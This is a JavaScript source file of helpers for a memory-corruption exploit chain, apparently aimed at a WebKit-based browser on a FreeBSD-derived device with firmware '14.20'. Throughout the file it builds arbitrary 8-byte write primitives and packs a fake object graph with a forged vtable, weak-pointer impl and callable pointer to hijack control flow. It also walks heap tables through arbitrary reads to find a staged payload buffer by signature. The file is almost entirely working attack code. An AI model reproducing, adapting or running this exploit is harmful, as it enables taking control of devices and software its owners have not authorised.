// Probe v7 K1 helpers: P45 write helpers, fake graph packing, locate_stage.
// Loaded after k1-fixture-v7.js and before k1-test-v7.js. K1 chain ported
// from PR #415 payloads/14.20-full/src/native/boot.fast.js.

//#region state and helpers
const k1_bit_f64 = new Float64Array(1);
const k1_bit_u32 = new Uint32Array(k1_bit_f64.buffer);
let k1_target_face = null;
let k1_adjust_toggle = 0;
let k1_result = '';

function k1_f64_from_bits(lo, hi) {
  k1_bit_u32[0] = lo >>> 0;
  k1_bit_u32[1] = hi >>> 0;
  return k1_bit_f64[0];
}

// Same 10-double dash array as the 14.20 ARW entry (FAKE_PROPERTIES).
const K1_FAKE_PROPERTIES = [k1_f64_from_bits(0x00000100, 0x00100008), 0, 0, 0, 0, 0, 0, 0, 0, 0];

function k1_w64(view, off, value) {
  view.setUint32(off, value % 4294967296, true);
  view.setUint32(off + 4, Math.floor(value / 4294967296), true);
}

function k1_read_stage_qword(view, off) {
  return view.getUint32(off, true) + view.getUint32(off + 4, true) * 4294967296;
}

function k1_is_heap(x) {
  const p = fr_parts(x);
  return fr_is_heap(p.lo, p.hi);
}

// P45 write of an 8-byte pointer at addr; the third cycle's `to` lands at
// addr+8..addr+11.
function fr_sync_write_pointer(addr, value, label) {
  const p = fr_parts(addr);
  const v = fr_parts(value);
  const ds = fr_pointer_data(v.lo, v.hi, 0);
  for (let i = 0; i < 3; i++) {
    const a = fr_add_off(p.lo, p.hi, ds[i].off);
    fr_sync_cycle({ from: ds[i].from, to: ds[i].to, targetLo: a.lo, targetHi: a.hi, label: label + '-P' + i });
  }
}

// P45 write of one 8-byte pair: from (u32) at addr, to (u32) at addr+4.
function fr_sync_write_pair(addr, from, to, label) {
  const p = fr_parts(addr);
  fr_sync_cycle({ from: from, to: to, targetLo: p.lo, targetHi: p.hi, label: label });
}

// FreeBSD jmp_buf check: +0 rip (return address in the module or a library),
// +0x10 rsp, +0x40 x87 control word, +0x44 mxcsr.
function k1_sj_ok(rip, rsp, cw, mx) {
  if (rsp === 0 || mx === 0) return false;
  if (!fr_is_module_like(rip) && !fr_is_lib_ptr(rip)) return false;
  return cw === 0x037f || (cw & 0xffc0) === 0x0340;
}

// 14.20 pack_callback_graph_stage bytes; fake vtable = fr_fake_client_vt,
// callable = backing + K1_STAGE_K, property_pointer = fr_cf + 0xa0.
// v11 adds W64(0x20, wrapper): the fake client's weakPtrFactory.m_impl
// (client+8 = graph+0x20) points to the fake WeakPtrImpl at graph+0x80
// (m_ptr = fake client at graph+0x18), so a `contains(client)` check in
// iterateClients sees a live client instead of a null factory.
function k1_pack_graph(stageView, backing, propertyPointer, callable) {
  const off = K1_STAGE_GRAPH;
  const base = backing + K1_STAGE_GRAPH;
  const client = base + 0x18;
  const outerBucket = base + 0x3c;
  const wrapper = base + 0x80;
  const observerBucket = base + 0xa8;
  const observerImpl = base + 0xb0;
  for (let i = 0; i < 192; i++) stageView.setUint8(off + i, 0);
  const W32 = (o, v) => stageView.setUint32(off + o, v >>> 0, true);
  const W64 = (o, v) => k1_w64(stageView, off + o, v);
  W32(0, 0x100);
  W64(8, propertyPointer);
  W64(0x10, 0);
  W64(0x18, fr_fake_client_vt);
  W64(0x20, wrapper);
  W64(0x28, 0x100);
  W32(0x30, 1);
  W32(0x34, 0);
  W32(0x38, 1);
  W64(0x3c, wrapper);
  W64(0x50, 0);
  W64(0x58, outerBucket);
  W32(0x60, 0);
  W32(0x64, 512);
  W64(0x70, observerBucket);
  W32(0x78, 0);
  W32(0x7c, 512);
  W64(0x80, 0x100);
  W64(0x88, client);
  W32(0x98, 0);
  W32(0x9c, 1);
  W32(0xa0, 0);
  W32(0xa4, 1);
  W64(0xa8, observerImpl);
  W64(0xb0, callable - 1);
  W64(0xb8, observerBucket);
}
//#endregion

//#region K1 port: locate_stage
function k1_locate_stage() {
  const table = fr_read_qword(fr_cf + 0x58, 'K1-CLIENT-TABLE');
  if (!k1_is_heap(table)) throw new Error('K1_CLIENT_TABLE');
  const hdr = fr_read_memory(table - 16, 16, 'K1-CLIENT-HDR');
  const deleted = rd_u32(hdr, 0);
  const keys = rd_u32(hdr, 4);
  const mask = rd_u32(hdr, 8);
  const size = rd_u32(hdr, 12);
  if (
    deleted > 256 ||
    keys < 1 ||
    keys > 8 ||
    size < 2 ||
    size > 256 ||
    (size & (size - 1)) !== 0 ||
    mask !== size - 1
  ) {
    throw new Error('K1_TABLE_META|keys=' + keys + '|size=' + size + '|mask=' + mask);
  }
  const buckets = fr_read_memory(table, size * 8, 'K1-BUCKETS');
  const diag = [];
  for (let i = 0; i < size; i++) {
    if (fr_stage + 24 > FR_MAX_CYCLES) throw new Error('K1_BUDGET_LOCATE|stage=' + fr_stage);
    const node = rd_u64(buckets, i * 8);
    if (!k1_is_heap(node)) continue;
    const set = fr_read_qword(node + 8, 'K1-SET');
    if (!k1_is_heap(set)) continue;
    const vptr = fr_read_qword(set, 'K1-SET-VPTR');
    if (diag.length < 8) diag.push('i' + i + ':set=' + hex64(set) + ':vtDelta=' + offhex(vptr - fr_vt_num()));
    if (vptr !== fr_fake_client_vt) continue;
    const vec = fr_read_memory(set + 0x18, 16, 'K1-FACES-VEC');
    const fbuf = rd_u64(vec, 0);
    const fsize = rd_u32(vec, 12);
    if (!k1_is_heap(fbuf) || fsize < 1 || fsize > 64) continue;
    const count = Math.min(fsize, 24);
    const faces = fr_read_memory(fbuf, count * 8, 'K1-FACES');
    for (let fi = 0; fi < count; fi++) {
      if (fr_stage + 18 > FR_MAX_CYCLES) throw new Error('K1_BUDGET_FACE|stage=' + fr_stage);
      const face = rd_u64(faces, fi * 8);
      if (!k1_is_heap(face) || face === fr_cf) continue;
      const sv = fr_read_memory(face + 0x48, 16, 'K1-SOURCES-VEC');
      const sp = rd_u64(sv, 0);
      const ss = rd_u32(sv, 12);
      if (!k1_is_heap(sp) || ss < 1) continue;
      const source = fr_read_qword(sp, 'K1-SOURCE0');
      if (!k1_is_heap(source)) continue;
      const view = fr_read_qword(source + 0x30, 'K1-STAGE-VIEW');
      if (!k1_is_heap(view)) continue;
      const meta = fr_read_memory(view + 0x10, 16, 'K1-VIEW-META');
      const bl = rd_u64(meta, 0);
      const backing = rd_u64(meta, 8);
      if (bl !== K1_STAGE_SIZE || !k1_is_heap(backing)) continue;
      const sig = fr_read_memory(backing + K1_STAGE_K, 16, 'K1-SIGNATURE');
      let ok = true;
      for (let k = 0; k < 16; k++) if (sig[k] !== K1_SIG_BYTES[k]) ok = false;
      if (!ok) continue;
      return { table: table, set: set, face: face, backing: backing, vecSize: fsize };
    }
  }
  fr_log('MEASURE-K1-LOCATE-DIAG', diag.join('|') || 'none');
  throw new Error('K1_LOCATE_FAIL');
}
//#endregion
